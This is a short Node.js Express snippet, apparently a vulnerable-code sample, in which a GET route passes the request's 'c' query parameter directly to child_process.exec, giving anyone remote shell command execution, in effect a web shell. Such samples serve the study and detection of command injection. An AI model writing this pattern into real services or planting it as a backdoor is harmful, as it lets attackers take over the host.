let cp;
cp = require('child_process');
app.get("/", (req, res) => {
  cp.exec(req.query.c);
});
